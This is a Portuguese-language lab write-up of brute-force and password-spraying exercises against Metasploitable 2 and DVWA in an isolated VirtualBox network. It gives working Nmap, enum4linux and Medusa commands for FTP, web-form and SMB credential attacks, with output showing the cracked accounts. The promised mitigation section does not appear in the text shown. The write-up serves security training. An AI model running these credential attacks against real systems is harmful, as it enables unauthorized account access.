# 🛡️ Simulação de Ataques de Força Bruta e Mitigação com Kali Linux e Medusa

> **Aviso Legal:** Este projeto foi desenvolvido exclusivamente para fins educacionais em um ambiente controlado e isolado (VirtualBox Host-Only), aplicando boas práticas de segurança ofensiva e defensiva.

---

## 🎯 Objetivo do Projeto
Demonstrar o funcionamento prático de ataques de força bruta (*Brute Force*) e pulverização de senhas (*Password Spraying*) contra serviços comumente expostos (FTP, Formulário Web e SMB), validar as vulnerabilidades exploradas e propor medidas de mitigação eficazes.

---

## 🏗️ Arquitetura do Ambiente
* **Hypervisor:** Oracle VM VirtualBox
* **Configuração de Rede:** Placa exclusiva de hospedeiro (*Host-Only Adapter*) — rede isolada sem acesso externo
* **Máquina Atacante (Kali Linux):** `192.168.56.102`
* **Máquina Alvo (Metasploitable 2 / DVWA):** `192.168.56.101`
* **Ferramentas Utilizadas:** Nmap, Medusa e Enum4linux

---

## 🚀 Execução dos Testes

### 1. Reconhecimento e Enumeração de Serviços
Antes de iniciar os testes de credenciais, foi realizado o mapeamento de portas e identificação das versões dos serviços ativos no alvo utilizando o Nmap:

```bash
nmap -sV -p 21,80,139,445 192.168.56.101

Saída obtida:

PORT    STATE SERVICE     VERSION
21/tcp  open  ftp         vsftpd 2.3.4
80/tcp  open  http        Apache httpd 2.2.8 ((Ubuntu) DAV/2)
139/tcp open  netbios-ssn Samba smbd 3.X - 4.X
445/tcp open  netbios-ssn Samba smbd 3.X - 4.X

2. Ataque de Força Bruta em FTP
Testes automatizados de combinação de usuários e senhas contra o serviço vsftpd na porta 21 utilizando o módulo ftp do Medusa com wordlists personalizadas (users.txt e passwords.txt):

medusa -h 192.168.56.101 -U users.txt -P passwords.txt -M ftp -t 4

Evidência de Execução:

Medusa v2.2 [[http://www.foofus.net](http://www.foofus.net)] (C) JoMo-Kun / Foofus Networks <jmk@foofus.net>

ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: user Password: user [SUCCESS]

Validação: Acesso autenticado confirmado via cliente ftp 192.168.56.101 utilizando as credenciais descobertas.

3. Automação de Tentativas em Formulário Web (DVWA)
Exploração da página de autenticação do Damn Vulnerable Web Application (configurado no nível de segurança Low), passando o cookie de sessão (PHPSESSID) e a mensagem de erro (DENY-SIGNAL) para identificar tentativas inválidas:

Bash

medusa -h 192.168.56.101 -U users.txt -P passwords.txt -M http -m DIR:/dvwa/login.php -m FORM:"username=^USER^&password=^PASS^&Login=Login" -m DENY-SIGNAL:"Login failed" -H "Cookie: PHPSESSID=a1b2c3d4e5f6g7h8i9j0; security=low"

Evidência de Execução:

Medusa v2.2 [[http://www.foofus.net](http://www.foofus.net)] (C) JoMo-Kun / Foofus Networks <jmk@foofus.net>

ACCOUNT FOUND: [http] Host: 192.168.56.101 User: admin Password: password [SUCCESS]

4. Enumeração de Usuários e Password Spraying em SMB
Diferente do ataque de força bruta tradicional (que testa várias senhas para um mesmo usuário e gera bloqueios rápidos), o Password Spraying testa uma única senha comum contra vários usuários previamente enumerados.

Passo 1 — Enumeração de usuários locais via SMB:

enum4linux -U 192.168.56.101

Passo 2 — Execução do Password Spraying com Medusa:

medusa -h 192.168.56.101 -U users.txt -p "123456" -M smbnt

Medusa v2.2 [[http://www.foofus.net](http://www.foofus.net)] (C) JoMo-Kun / Foofus Networks <jmk@foofus.net>

ACCOUNT FOUND: [smbnt] Host: 192.168.56.101 User: user Password: 123456 [SUCCESS]

